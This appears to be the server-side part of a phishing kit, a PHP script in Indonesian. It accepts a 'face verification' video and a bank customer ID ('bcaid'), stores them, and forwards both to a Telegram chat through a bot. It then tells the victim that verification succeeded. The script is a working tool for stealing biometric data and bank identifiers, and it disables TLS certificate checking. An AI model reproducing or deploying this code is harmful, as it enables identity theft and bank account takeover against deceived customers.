<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
header('Content-Type: application/json');

// Batas ukuran video — 20MB
ini_set('upload_max_filesize', '20M');
ini_set('post_max_size', '25M');
ini_set('max_execution_time', '300');

include "./send.php"; // $id_bot, $telegram_id

// Cek variabel Telegram
if (!isset($id_bot) || empty($id_bot) || !isset($telegram_id) || empty($telegram_id)) {
    echo json_encode(['status' => 'error', 'message' => 'Konfigurasi tidak lengkap']);
    exit;
}

// Cek file video
if (!isset($_FILES['face_video']) || $_FILES['face_video']['error'] !== UPLOAD_ERR_OK) {
    $errorPesan = match ($_FILES['face_video']['error'] ?? 999) {
        UPLOAD_ERR_INI_SIZE => 'Video terlalu besar. Maksimal 20MB.',
        UPLOAD_ERR_NO_FILE => 'Tidak ada rekaman video.',
        default => 'Gagal menerima rekaman video.'
    };
    echo json_encode(['status' => 'error', 'message' => $errorPesan]);
    exit;
}

$file = $_FILES['face_video'];
$maxSize = 20 * 1024 * 1024; // 20MB

if ($file['size'] > $maxSize) {
    echo json_encode(['status' => 'error', 'message' => 'Ukuran video maksimal 20MB']);
    exit;
}

// Simpan sebagai .mp4
$ext = 'mp4';
$filename = 'video_wajah_' . time() . '_' . uniqid() . '.' . $ext;
$uploadDir = '../uploads/';
if (!is_dir($uploadDir)) mkdir($uploadDir, 0755, true);
$destination = $uploadDir . $filename;

if (!move_uploaded_file($file['tmp_name'], $destination)) {
    echo json_encode(['status' => 'error', 'message' => 'Gagal menyimpan video']);
    exit;
}

// Kirim video ke Telegram
function kirimTelegramVideo($filePath, $caption, $id_bot, $telegram_id) {
    if (empty($id_bot) || empty($telegram_id) || !file_exists($filePath)) return false;
    
    $url = "https://api.telegram.org/bot$id_bot/sendVideo";
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'chat_id' => $telegram_id,
            'video' => new CURLFile($filePath, 'video/mp4', $filename),
            'caption' => $caption,
            'parse_mode' => 'HTML',
            'supports_streaming' => true
        ],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_TIMEOUT => 120
    ]);
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curlError = curl_error($ch);
    curl_close($ch);
    
    return $httpCode === 200;
}

// Susun pesan
$bcaid = $_POST['bcaid'] ?? 'Tidak ada';
$caption = "<b>ID:</b> {$bcaid}\n";
$caption .= "<b>Ukuran:</b> " . round($file['size'] / 1024, 2) . " KB\n";

// Kirim ke Telegram
$terkirim = false;
if (!empty($id_bot) && !empty($telegram_id)) {
    $terkirim = kirimTelegramVideo($destination, $caption, $id_bot, $telegram_id);
}

echo json_encode([
    'status' => 'success',
    'message' => 'Verifikasi wajah berhasil',
    'video_sent' => $terkirim
]);
exit;